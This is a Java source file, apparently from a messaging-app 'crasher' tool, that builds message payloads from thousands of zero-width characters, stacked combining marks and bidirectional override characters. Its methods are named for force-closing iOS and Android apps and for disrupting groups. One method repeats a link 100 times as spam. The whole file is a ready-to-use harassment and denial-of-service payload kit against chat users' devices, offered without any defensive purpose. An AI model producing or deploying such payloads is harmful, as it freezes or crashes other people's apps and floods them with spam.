package com.itach.crasher;

import java.util.Random;

public class Payloads {
    private static final Random R = new Random();

    private static String invisible(int n) {
        String[] chars = {"\u200B", "\u200C", "\u200D", "\u2060", "\uFEFF"};
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < n; i++) sb.append(chars[R.nextInt(chars.length)]);
        return sb.toString();
    }

    private static String zalgo(int len, int intensity) {
        StringBuilder sb = new StringBuilder();
        int[] marks = {0x0300,0x0301,0x0302,0x0303,0x0304,0x0305,0x0306,0x0307,0x0308,0x0309,
                       0x030A,0x030B,0x030C,0x030D,0x030E,0x030F,0x0310,0x0311,0x0312,0x0313};
        for (int i = 0; i < len; i++) {
            sb.append('a');
            for (int j = 0; j < intensity; j++) sb.appendCodePoint(marks[R.nextInt(marks.length)]);
        }
        return sb.toString();
    }

    public static String delayInvisible() {
        return "Halo" + invisible(6000);
    }

    public static String delayVisible() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 800; i++) sb.append("⁠᯽ꦽ⁠᯽ꦽ⁠");
        return sb.toString();
    }

    public static String fcIos() {
        return "\u202E\u202E\u202E\u202E" + zalgo(300, 25) +
               "\uD83D\uDC4D\uD83C\uDFFB" + "\u202C" + invisible(4000);
    }

    public static String fcAndroid() {
        StringBuilder sb = new StringBuilder();
        sb.append("\u200E\u202A\u202D\u202B\u202C\u202E");
        for (int i = 0; i < 2000; i++) sb.append("\u06D4\u06D4\u06D4");
        sb.append(zalgo(800, 30));
        return sb.toString();
    }

    public static String crashClick() {
        return "\uD83D\uDCA5" + invisible(8000) + zalgo(500, 40);
    }

    public static String spamMbokep(String link) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 100; i++) sb.append("SPAM ").append(link).append("\n");
        return sb.toString();
    }

    public static String blank() {
        return invisible(100) + "\u202E" + invisible(100);
    }

    public static String bannedGrub() {
        return zalgo(150, 15) + invisible(4000);
    }

    public static String bugGrub() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 40; i++) sb.append(zalgo(30, 12)).append("\u202E");
        return sb.toString();
    }
}
